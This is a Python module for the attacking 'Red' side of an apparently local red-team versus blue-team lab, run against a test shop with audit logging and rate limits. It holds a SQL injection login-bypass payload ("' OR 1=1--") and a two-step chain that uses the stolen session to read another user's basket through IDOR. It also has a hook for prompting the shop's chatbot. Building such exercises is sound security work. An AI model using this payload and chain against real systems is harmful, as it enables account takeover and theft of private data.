"""The Red side: the agent of software-security/, unchanged, pointed at the lab shop."""
import json

import httpx

from agent.chain import ChainPlanner, ChainStep
from agent.execution import ScopedClient
from agent.llm_client import LLMClient
from agent.orchestrator import load_assets
from agent.runner import execute_run
from agent.state import StateStore
from agent.verifier import VerifyResult
from loop.shop import ACCOUNTS, TEST_PASSWORD

ADDRESS = "127.0.0.66"  # Red's own address on this computer, so Blue can block Red and nobody else
INJECTION = {"email": "' OR 1=1--", "password": "x"}


class Red:
    def __init__(self, run_id, shop_url, grc_url, out):
        self.run_id, self.shop_url, self.grc_url, self.out = run_id, shop_url, grc_url, out
        self.client = ScopedClient(run_id, min_interval_sec=0.05, audit_log=out / "red_audit.jsonl",
                                   transport=httpx.HTTPTransport(local_address=ADDRESS))
        self.state = StateStore(run_id, db_path=out / "red_state.db")
        self.llm = LLMClient()  # offline without a key: the planner then keeps the order of the GRC tiers

    def get_context(self):
        """API-01. The profiles hold Docker addresses, and the lab shop answers for all three web assets."""
        assets = load_assets(self.grc_url + "/api/v1/assets/profile", self.client)
        return [{**a, "ip_or_url": self.shop_url} if a["ip_or_url"].startswith("http") else a for a in assets]

    def prepare(self):
        """Log in with our two test accounts. user_b's own private note is the proof that IDOR and BOLA need."""
        for label, email in ACCOUNTS.items():
            answer = self.client.post(self.shop_url + "/rest/user/login", json={"email": email, "password": TEST_PASSWORD})
            self.state.save_credential(label, "jwt", answer.json()["authentication"]["token"])
        return {"user_b_secret": self._note("/rest/basket/2"), "order_secret": self._note("/api/Orders/2")}

    def _note(self, path, stage=1, token=None):
        token = token or self.state.get_credential("user_b", "jwt")
        return self.client.get(self.shop_url + path, stage, headers={"Authorization": f"Bearer {token}"}).json().get("note", "")

    def ask_chatbot(self, prompt):
        return self.client.post(self.shop_url + "/chat", json={"message": prompt}).json().get("answer", "")

    def chain(self, secret):
        """Two steps where the second one uses what the first one stole."""
        def log_in(_, __):
            answer = self.client.post(self.shop_url + "/rest/user/login", 1, json=INJECTION)
            token = answer.json().get("authentication", {}).get("token")
            return VerifyResult(bool(token), "boolean_diff", "The injected login returned a session of another customer."
                                if token else "The injected login gave no session.",
                                {"request": f"POST /rest/user/login {json.dumps(INJECTION)}"}), token

        def read_basket(_, found):
            proven = bool(secret) and self._note("/rest/basket/2", 2, found["session"]) == secret
            return VerifyResult(proven, "two_account_compare", "The stolen session read the private note of user_b."
                                if proven else "The note could not be read.", {"request": "GET /rest/basket/2"}), None

        return ChainPlanner([ChainStep("SQLi login bypass", "CWE-89", None, "session", log_in),
                             ChainStep("IDOR reads another user's basket", "CWE-639", "session", None, read_basket)])

    def attack(self, assets):
        """Returns the API-03 records. The agent only exports what one of its tests has proven."""
        secrets = self.prepare()
        _, summary = execute_run(assets, self.client, self.state, exercise_run_id=self.run_id, creds=secrets, llm=self.llm,
                                 ask_llm=self.ask_chatbot, chain=self.chain(secrets["user_b_secret"]), out_dir=self.out,
                                 mode="integrated", target=self.shop_url, log=lambda text: None)
        return json.loads((self.out / "findings.json").read_text(encoding="utf-8")), summary

    def publish(self, findings):
        """API-03. Sends the exported records as they are, so the ids in the file and in GRC are the same."""
        return [self.client.post(self.grc_url + "/api/v1/findings", json=f) for f in findings]

    def try_again(self):
        """The same injection once more. Returns (status, what blocked it)."""
        answer = self.client.post(self.shop_url + "/rest/user/login", json=INJECTION)
        return answer.status_code, answer.headers.get("X-Blocked-By")

    def close(self):
        self.client.close()
        self.state.close()
